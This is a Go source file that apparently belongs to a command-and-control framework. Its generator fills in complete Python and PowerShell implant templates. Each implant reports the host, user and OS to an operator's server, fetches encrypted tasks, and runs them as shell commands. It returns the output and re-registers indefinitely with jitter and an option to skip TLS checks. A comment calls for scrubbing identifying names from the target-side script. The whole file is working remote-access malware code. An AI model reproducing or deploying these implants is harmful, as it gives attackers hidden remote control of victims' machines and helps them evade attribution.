package native

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"strings"
	"unicode/utf8"

	"github.com/Autumn-27/artex/config"
)

const defaultImplantMaxOutputBytes = 524288

// PayloadParams is everything a generated implant needs. Secret is the
// bootstrap secret; it is embedded in the script by design (the operator hands
// the script to the target). Never log or persist the rendered text server-side.
type PayloadParams struct {
	BaseURL        string // e.g. https://203.0.113.10:8443 (no trailing slash)
	PathToken      string
	PayloadToken   string
	Secret         string
	PollSeconds    int
	JitterPct      int
	MaxOutputBytes int
	ProxyURL       string
	InsecureTLS    bool
	RegisterURI    string
	PollURI        string
	ResultURI      string
	Headers        map[string]string
	SignHeader     string
	SessionCookie  string
	EnvelopeField  string
}

// ApplyListenerConfig merges non-zero/non-empty settings from ListenerConfig into p.
func (p *PayloadParams) ApplyListenerConfig(cfg ListenerConfig) {
	if p == nil {
		return
	}
	if p.PollSeconds <= 0 && cfg.PollSeconds > 0 {
		p.PollSeconds = cfg.PollSeconds
	}
	if p.JitterPct <= 0 && cfg.JitterPct > 0 {
		p.JitterPct = cfg.JitterPct
	}
	if p.MaxOutputBytes <= 0 && cfg.MaxOutputBytes > 0 {
		p.MaxOutputBytes = cfg.MaxOutputBytes
	}
	if p.ProxyURL == "" && cfg.ProxyURL != "" {
		p.ProxyURL = cfg.ProxyURL
	}
	if !p.InsecureTLS && cfg.InsecureTLS {
		p.InsecureTLS = true
	}
	if p.RegisterURI == "" && cfg.RegisterURI != "" {
		p.RegisterURI = cfg.RegisterURI
	}
	if p.PollURI == "" && cfg.PollURI != "" {
		p.PollURI = cfg.PollURI
	}
	if p.ResultURI == "" && cfg.ResultURI != "" {
		p.ResultURI = cfg.ResultURI
	}
	if len(p.Headers) == 0 && len(cfg.Headers) > 0 {
		p.Headers = cfg.Headers
	}
	if p.SignHeader == "" && cfg.SignHeader != "" {
		p.SignHeader = cfg.SignHeader
	}
	if p.SessionCookie == "" && cfg.SessionCookie != "" {
		p.SessionCookie = cfg.SessionCookie
	}
	if p.EnvelopeField == "" && cfg.EnvelopeField != "" {
		p.EnvelopeField = cfg.EnvelopeField
	}
}

func normalizePayloadParams(p PayloadParams) PayloadParams {
	c2cfg := config.Snapshot().Config.C2
	if p.PollSeconds <= 0 {
		if c2cfg.DefaultPollSeconds > 0 {
			p.PollSeconds = c2cfg.DefaultPollSeconds
		} else {
			p.PollSeconds = defaultPollSeconds
		}
	}
	if p.JitterPct < 0 {
		p.JitterPct = 0
	} else if p.JitterPct == 0 && c2cfg.DefaultJitterPct > 0 {
		p.JitterPct = c2cfg.DefaultJitterPct
	}
	if p.JitterPct > 90 {
		p.JitterPct = 90
	}
	if p.MaxOutputBytes <= 0 {
		if c2cfg.MaxOutputBytes > 0 {
			p.MaxOutputBytes = c2cfg.MaxOutputBytes
		} else {
			p.MaxOutputBytes = defaultImplantMaxOutputBytes
		}
	}
	p.BaseURL = strings.TrimRight(p.BaseURL, "/")
	p.ProxyURL = strings.TrimSpace(p.ProxyURL)
	p.SignHeader = strings.TrimSpace(p.SignHeader)
	if p.SignHeader == "" {
		p.SignHeader = defaultSignHeader
	}
	p.SessionCookie = strings.TrimSpace(p.SessionCookie)
	p.EnvelopeField = strings.TrimSpace(p.EnvelopeField)
	if p.EnvelopeField == "" {
		p.EnvelopeField = defaultEnvelopeField
	}
	return p
}

// GeneratePayload renders one script implant. Supported: python (Linux/Unix，
// 依赖 `cryptography`), powershell (PowerShell 7 / .NET AesGcm)。Bash is not
// emitted (no portable AEAD without extra binaries) — the API returns an error.
func GeneratePayload(osName, format string, p PayloadParams) (string, error) {
	if p.BaseURL == "" || p.PathToken == "" || p.PayloadToken == "" || p.Secret == "" {
		return "", fmt.Errorf("payload 参数不完整")
	}
	p = normalizePayloadParams(p)
	switch strings.ToLower(strings.TrimSpace(osName)) {
	case "windows", "win":
		return renderPowerShell(p), nil
	case "linux", "unix", "macos", "darwin", "":
		if strings.EqualFold(format, "powershell") {
			return renderPowerShell(p), nil
		}
		return renderPython(p), nil
	default:
		return "", fmt.Errorf("暂不支持 os=%s（可用 windows/linux）", osName)
	}
}

func b64(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }

// pyQuote formats s as a valid UTF-8 safe Python double-quoted string literal,
// escaping backslashes, quotes, NUL bytes (\x00), newlines, and control bytes.
func pyQuote(s string) string {
	if !utf8.ValidString(s) {
		s = strings.ToValidUTF8(s, "\uFFFD")
	}
	var b strings.Builder
	b.Grow(len(s) + 2)
	b.WriteByte('"')
	for _, r := range s {
		switch r {
		case '\\':
			b.WriteString(`\\`)
		case '"':
			b.WriteString(`\"`)
		case '\x00':
			b.WriteString(`\x00`)
		case '\n':
			b.WriteString(`\n`)
		case '\r':
			b.WriteString(`\r`)
		case '\t':
			b.WriteString(`\t`)
		default:
			if r < 0x20 || r == 0x7f {
				fmt.Fprintf(&b, `\x%02x`, r)
			} else {
				b.WriteRune(r)
			}
		}
	}
	b.WriteByte('"')
	return b.String()
}

func psQuote(s string) string {
	if !utf8.ValidString(s) {
		s = strings.ToValidUTF8(s, "\uFFFD")
	}
	// Strip embedded NUL bytes to avoid PowerShell string termination issues in native APIs.
	s = strings.ReplaceAll(s, "\x00", "")
	// PowerShell single-quoted strings only need '' escaping.
	return "'" + strings.ReplaceAll(s, "'", "''") + "'"
}

func endpointPathsForPayload(p PayloadParams) (regPath, pollPath, resPath string) {
	prefix := "/c2/" + p.PathToken + "/"
	regPath = resolveEndpointPath(prefix, p.RegisterURI, "register")
	pollPath = resolveEndpointPath(prefix, p.PollURI, "poll")
	resPath = resolveEndpointPath(prefix, p.ResultURI, "result")
	return regPath, pollPath, resPath
}

func renderPythonHeaders(headers map[string]string) string {
	if len(headers) == 0 {
		return "{}"
	}
	b, err := json.Marshal(headers)
	if err != nil {
		return "{}"
	}
	return string(b)
}

func renderPowerShellHeaders(headers map[string]string) string {
	if len(headers) == 0 {
		return "@{}"
	}
	var b strings.Builder
	b.WriteString("@{")
	first := true
	for k, v := range headers {
		if strings.TrimSpace(k) == "" {
			continue
		}
		if !first {
			b.WriteString("; ")
		}
		first = false
		b.WriteString(psQuote(k))
		b.WriteString("=")
		b.WriteString(psQuote(v))
	}
	b.WriteString("}")
	return b.String()
}

func renderPython(p PayloadParams) string {
	regPath, pollPath, resPath := endpointPathsForPayload(p)
	insecure := "False"
	if p.InsecureTLS {
		insecure = "True"
	}
	return strings.NewReplacer(
		"{{BASE}}", pyQuote(p.BaseURL),
		"{{PATH}}", pyQuote(p.PathToken),
		"{{TOKEN}}", pyQuote(p.PayloadToken),
		"{{SECRET}}", pyQuote(p.Secret),
		"{{POLL}}", fmt.Sprintf("%d", p.PollSeconds),
		"{{JITTER}}", fmt.Sprintf("%d", p.JitterPct),
		"{{MAX_OUT}}", fmt.Sprintf("%d", p.MaxOutputBytes),
		"{{PROXY}}", pyQuote(p.ProxyURL),
		"{{INSECURE_TLS}}", insecure,
		"{{REG_PATH}}", pyQuote(regPath),
		"{{POLL_PATH}}", pyQuote(pollPath),
		"{{RES_PATH}}", pyQuote(resPath),
		"{{HEADERS_JSON}}", pyQuote(renderPythonHeaders(p.Headers)),
		"{{SIGN_HEADER}}", pyQuote(p.SignHeader),
		"{{SESSION_COOKIE}}", pyQuote(p.SessionCookie),
		"{{ENV_FIELD}}", pyQuote(p.EnvelopeField),
	).Replace(pythonTemplate)
}

func renderPowerShell(p PayloadParams) string {
	regPath, pollPath, resPath := endpointPathsForPayload(p)
	insecure := "$false"
	if p.InsecureTLS {
		insecure = "$true"
	}
	return strings.NewReplacer(
		"{{BASE}}", psQuote(p.BaseURL),
		"{{PATH}}", psQuote(p.PathToken),
		"{{TOKEN}}", psQuote(p.PayloadToken),
		"{{SECRET}}", psQuote(p.Secret),
		"{{POLL}}", fmt.Sprintf("%d", p.PollSeconds),
		"{{JITTER}}", fmt.Sprintf("%d", p.JitterPct),
		"{{MAX_OUT}}", fmt.Sprintf("%d", p.MaxOutputBytes),
		"{{PROXY}}", psQuote(p.ProxyURL),
		"{{INSECURE_TLS}}", insecure,
		"{{REG_PATH}}", psQuote(regPath),
		"{{POLL_PATH}}", psQuote(pollPath),
		"{{RES_PATH}}", psQuote(resPath),
		"{{HEADERS_PS}}", renderPowerShellHeaders(p.Headers),
		"{{SIGN_HEADER}}", psQuote(p.SignHeader),
		"{{SESSION_COOKIE}}", psQuote(p.SessionCookie),
		"{{ENV_FIELD}}", psQuote(p.EnvelopeField),
	).Replace(powerShellTemplate)
}

// 目标侧去标识：模板里不得出现平台名/内部域名/项目标识。
const pythonTemplate = `import base64, getpass, hashlib, hmac, json, os, platform, random, socket, ssl, subprocess, sys, time, urllib.request, uuid
try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
except Exception:
    sys.exit("missing dependency: cryptography")
BASE = {{BASE}}
PATH = {{PATH}}
TOKEN = {{TOKEN}}
SECRET = {{SECRET}}.encode()
POLL = {{POLL}}
JITTER = {{JITTER}}
MAX_OUT = {{MAX_OUT}}
PROXY = {{PROXY}}
INSECURE_TLS = {{INSECURE_TLS}}
REG_PATH = {{REG_PATH}}
POLL_PATH = {{POLL_PATH}}
RES_PATH = {{RES_PATH}}
EXTRA_HEADERS = json.loads({{HEADERS_JSON}})
SIGN_HEADER = {{SIGN_HEADER}}
SESSION_COOKIE = {{SESSION_COOKIE}}
ENV_FIELD = {{ENV_FIELD}}

def build_opener():
    handlers = []
    if PROXY:
        handlers.append(urllib.request.ProxyHandler({"http": PROXY, "https": PROXY}))
    if INSECURE_TLS:
        ctx = ssl._create_unverified_context()
        handlers.append(urllib.request.HTTPSHandler(context=ctx))
    return urllib.request.build_opener(*handlers)

OPENER = build_opener()

def hkdf(secret, salt, info, n=32):
    prk = hmac.new(salt, secret, hashlib.sha256).digest()
    out, t, i = b"", b"", 1
    while len(out) < n:
        t = hmac.new(prk, t + info + bytes([i]), hashlib.sha256).digest()
        out += t
        i += 1
    return out[:n]

def post(path, payload, extra_hdrs=None):
    hdrs = dict(EXTRA_HEADERS)
    hdrs["Content-Type"] = "application/json"
    if extra_hdrs:
        hdrs.update(extra_hdrs)
    req = urllib.request.Request(BASE + path, data=payload, headers=hdrs)
    with OPENER.open(req, timeout=30) as r:
        return json.loads(r.read().decode())

def whoami():
    # USER/USERNAME 在容器与非交互 shell 里常为空；getpass 会回落到 uid/pwd 查询。
    for get in (lambda: os.getenv("USER", ""), lambda: os.getenv("USERNAME", ""), getpass.getuser):
        try:
            v = get() or ""
        except Exception:
            v = ""
        if v:
            return v
    return ""

def register():
    info = {"payload_token": TOKEN, "ts": int(time.time()), "nonce": uuid.uuid4().hex,
            "host": socket.gethostname(), "username": whoami(),
            "os": platform.system().lower(), "arch": platform.machine(), "pid": os.getpid()}
    body = json.dumps(info, separators=(",", ":")).encode()
    sig = hmac.new(SECRET, body, hashlib.sha256).hexdigest()
    return post(REG_PATH, body, {SIGN_HEADER: sig})["session_id"]

def register_forever():
    # 启动注册不能一次失败就退出：目标侧网络抖动、监听器重启窗口都会让首次
    # 注册抛 URLError。指数退避（5→60s）长期重试，直到注册成功或进程被杀。
    delay = 5
    while True:
        try:
            return register()
        except Exception:
            time.sleep(delay)
            if delay < 60:
                delay = min(delay * 2, 60)

def establish():
    # 服务端重启会丢掉内存里的会话密钥（DB 行还在），旧 SID 从此一律 401。
    # 重新注册并换新密钥，否则植入体虽活着却永远收不到任务。
    global SID, KEY, AES, SEQ
    SID = register_forever()
    KEY = hkdf(SECRET, PATH.encode(), ("c2-session-v1:" + SID).encode())
    AES = AESGCM(KEY)
    SEQ = 0

establish()

def sealed(obj):
    nonce = os.urandom(12)
    return base64.b64encode(nonce + AES.encrypt(nonce, json.dumps(obj, separators=(",", ":")).encode(), None)).decode()

def open_env(data):
    raw = base64.b64decode(data)
    return json.loads(AES.decrypt(raw[:12], raw[12:], None).decode())

def send(path, obj):
    global SEQ
    SEQ += 1
    obj = dict(obj)
    obj.update({"ts": int(time.time()), "seq": SEQ})
    hdrs = {}
    url_path = path
    if SESSION_COOKIE:
        hdrs["Cookie"] = SESSION_COOKIE + "=" + SID
    else:
        sep = "&" if "?" in path else "?"
        url_path = path + sep + "sid=" + SID
    return post(url_path, json.dumps({ENV_FIELD: sealed(obj)}).encode(), hdrs)

def clip_utf8(raw, limit):
    if limit <= 0 or len(raw) <= limit:
        return raw, False
    cut = limit
    while cut > 0 and (raw[cut] & 0xC0) == 0x80:
        cut -= 1
    if cut == 0:
        cut = limit
    return raw[:cut], True

def run(cmd):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=300)
        raw, trunc = clip_utf8(p.stdout + p.stderr, MAX_OUT)
        out = raw.decode("utf-8", "replace")
        return out, p.returncode, trunc
    except Exception as e:
        return "error: %s" % e, 1, False

def sleep_interval(base_sec):
    if JITTER <= 0:
        time.sleep(base_sec)
        return
    delta = base_sec * (JITTER / 100.0)
    time.sleep(max(0.1, base_sec + random.uniform(-delta, delta)))

while True:
    try:
        resp = send(POLL_PATH, {})
        env = open_env(resp[ENV_FIELD])
        for t in env.get("tasks", []):
            out, rc, trunc = run(t["command"])
            send(RES_PATH, {"task_id": t["id"], "status": "done" if rc == 0 else "failed",
                            "output": out, "error": "" if rc == 0 else ("exit=%d" % rc), "truncated": trunc})
        sleep_interval(POLL)
    except Exception as e:
        # 旧 SID 失效（服务端重启/会话过期）时重新注册；其他网络错误按间隔重试。
        if getattr(e, "code", None) == 401:
            establish()
            continue
        sleep_interval(max(5, POLL))
`

const powerShellTemplate = `$ErrorActionPreference = 'Stop'
$BASE = {{BASE}}
$PATHTOK = {{PATH}}
$TOKEN = {{TOKEN}}
$SECRET = [Text.Encoding]::UTF8.GetBytes({{SECRET}})
[int]$POLL = {{POLL}}
[int]$JITTER = {{JITTER}}
[int]$MAXOUT = {{MAX_OUT}}
$PROXY = {{PROXY}}
$INSECURE_TLS = {{INSECURE_TLS}}
$REG_PATH = {{REG_PATH}}
$POLL_PATH = {{POLL_PATH}}
$RES_PATH = {{RES_PATH}}
$EXTRA_HEADERS = {{HEADERS_PS}}
$SIGN_HEADER = {{SIGN_HEADER}}
$SESSION_COOKIE = {{SESSION_COOKIE}}
$ENV_FIELD = {{ENV_FIELD}}

function ConvertTo-B64([byte[]]$b) { [Convert]::ToBase64String($b) }
function Hmac([byte[]]$key, [byte[]]$data) {
  $h = [Security.Cryptography.HMACSHA256]::new($key); $h.ComputeHash($data)
}
function Hkdf([byte[]]$secret, [byte[]]$salt, [byte[]]$info, [int]$n) {
  [byte[]]$prk = Hmac $salt $secret
  $out = [Collections.Generic.List[byte]]::new(); [byte[]]$t = @(); $i = 1
  while ($out.Count -lt $n) {
    $buf = [Collections.Generic.List[byte]]::new()
    $buf.AddRange($t); $buf.AddRange($info); $buf.Add([byte]$i)
    [byte[]]$t = Hmac $prk $buf.ToArray(); $out.AddRange($t); $i++
  }
  return $out.GetRange(0, $n).ToArray()
}
function Post-Json([string]$path, $obj, [hashtable]$headers) {
  $json = if ($obj -is [string]) { $obj } else { $obj | ConvertTo-Json -Compress -Depth 8 }
  $body = [Text.Encoding]::UTF8.GetBytes($json)
  $merged = @{}
  foreach ($k in $EXTRA_HEADERS.Keys) { $merged[$k] = $EXTRA_HEADERS[$k] }
  if ($headers) { foreach ($k in $headers.Keys) { $merged[$k] = $headers[$k] } }
  $irmParams = @{
    Method      = 'Post'
    Uri         = ($BASE + $path)
    Body        = $body
    ContentType = 'application/json'
    Headers     = $merged
    TimeoutSec  = 30
  }
  if ($PROXY) { $irmParams['Proxy'] = $PROXY }
  if ($INSECURE_TLS) { $irmParams['SkipCertificateCheck'] = $true }
  Invoke-RestMethod @irmParams
}
function Seal($obj) {
  $aes = [Security.Cryptography.AesGcm]::new($KEY)
  $nonce = [byte[]]::new(12); [Security.Cryptography.RandomNumberGenerator]::Fill($nonce)
  $pt = [Text.Encoding]::UTF8.GetBytes(($obj | ConvertTo-Json -Compress -Depth 8))
  $ct = [byte[]]::new($pt.Length); $tag = [byte[]]::new(16)
  $aes.Encrypt($nonce, $pt, $ct, $tag)
  $all = [byte[]]::new(12 + $ct.Length + 16)
  [Array]::Copy($nonce, 0, $all, 0, 12); [Array]::Copy($ct, 0, $all, 12, $ct.Length); [Array]::Copy($tag, 0, $all, 12 + $ct.Length, 16)
  return (ConvertTo-B64 $all)
}
function OpenEnv([string]$data) {
  $raw = [Convert]::FromBase64String($data)
  $aes = [Security.Cryptography.AesGcm]::new($KEY)
  $ct = [byte[]]::new($raw.Length - 28); $tag = [byte[]]::new(16)
  [Array]::Copy($raw, 12, $ct, 0, $ct.Length); [Array]::Copy($raw, 12 + $ct.Length, $tag, 0, 16)
  $pt = [byte[]]::new($ct.Length); $aes.Decrypt($raw[0..11], $ct, $tag, $pt)
  return [Text.Encoding]::UTF8.GetString($pt) | ConvertFrom-Json
}

function Register-Implant {
  $reg = @{payload_token=$TOKEN; ts=[int][DateTimeOffset]::UtcNow.ToUnixTimeSeconds(); nonce=[guid]::NewGuid().ToString('N');
    host=[Environment]::MachineName; username=[Environment]::UserName; os='windows';
    arch=$env:PROCESSOR_ARCHITECTURE; pid=$PID} | ConvertTo-Json -Compress
  $regBytes = [Text.Encoding]::UTF8.GetBytes($reg)
  $sig = -join ((Hmac $SECRET $regBytes) | ForEach-Object { $_.ToString('x2') })
  return (Post-Json $REG_PATH $reg @{$SIGN_HEADER=$sig})
}
# 启动注册遇到网络抖动/监听器重启不能直接退出：指数退避重试（时间戳/签名
# 每次重算，避免超出服务端 ±5 分钟窗口）。Establish 同时用于「旧 SID 失效」后的重注册。
function Establish {
  $script:SID = $null
  $script:regDelay = 5
  while (-not $script:SID) {
    try { $script:SID = (Register-Implant).session_id }
    catch { Start-Sleep -Seconds $script:regDelay; if ($script:regDelay -lt 60) { $script:regDelay = [Math]::Min($script:regDelay * 2, 60) } }
  }
  $script:KEY = [byte[]](Hkdf $SECRET ([Text.Encoding]::UTF8.GetBytes($PATHTOK)) ([Text.Encoding]::UTF8.GetBytes('c2-session-v1:' + $script:SID)) 32)
  $script:SEQ = 0
}
Establish
function Send([string]$path, $obj) {
  $script:SEQ++
  $obj | Add-Member -NotePropertyName ts -NotePropertyValue ([int][DateTimeOffset]::UtcNow.ToUnixTimeSeconds()) -Force
  $obj | Add-Member -NotePropertyName seq -NotePropertyValue $script:SEQ -Force
  $hdrs = @{}
  $targetPath = $path
  if ($SESSION_COOKIE) {
    $hdrs['Cookie'] = ($SESSION_COOKIE + '=' + $script:SID)
  } else {
    $sep = if ($path.Contains('?')) { '&' } else { '?' }
    $targetPath = ($path + $sep + 'sid=' + $script:SID)
  }
  $payload = @{}
  $payload[$ENV_FIELD] = (Seal $obj)
  return Post-Json $targetPath $payload $hdrs
}
function Sleep-Interval([int]$baseSec) {
  if ($JITTER -le 0) { Start-Sleep -Seconds $baseSec; return }
  $ms = [int]($baseSec * 1000)
  $delta = [int]($ms * ($JITTER / 100.0))
  $wait = $ms + (Get-Random -Minimum (-$delta) -Maximum ($delta + 1))
  if ($wait -lt 100) { $wait = 100 }
  Start-Sleep -Milliseconds $wait
}
while ($true) {
  try {
    $resp = Send $POLL_PATH @{}
    $envObj = OpenEnv $resp.$ENV_FIELD
    foreach ($t in @($envObj.tasks)) {
      if (-not $t) { continue }
      $raw = ''
      $rc = 0
      try {
        $raw = (& cmd /c $t.command 2>&1 | Out-String)
        $rc = if ($null -eq $LASTEXITCODE) { 0 } else { [int]$LASTEXITCODE }
      } catch {
        $raw = ($_.Exception.Message | Out-String)
        $rc = 1
      }
      if ($null -eq $raw) { $raw = '' }
      $isTrunc = $raw.Length -gt $MAXOUT
      $out = if ($isTrunc) { $raw.Substring(0, $MAXOUT) } else { $raw }
      if ($isTrunc -and $out.Length -gt 0 -and [char]::IsHighSurrogate($out[$out.Length - 1])) {
        $out = $out.Substring(0, $out.Length - 1)
      }
      $st = if ($rc -ne 0) { 'error' } else { 'done' }
      $errMsg = if ($rc -ne 0) { "exit code $rc" } else { '' }
      Send $RES_PATH @{task_id=$t.id; status=$st; output=$out; error=$errMsg; truncated=$isTrunc} | Out-Null
    }
    Sleep-Interval $POLL
  } catch {
    $code = 0
    try { $code = [int]$_.Exception.Response.StatusCode } catch {}
    if ($code -eq 401) {
      # 服务端重启后内存会话失效：重新注册换新 SID/KEY，而不是永久空转。
      try { Establish } catch {}
    } else {
      Sleep-Interval ([Math]::Max(5, [int]$POLL))
    }
  }
}
`

// TokenHash is the value persisted in c2_payloads (the raw token never is).
func TokenHash(tok string) string { return tokenHash(tok) }
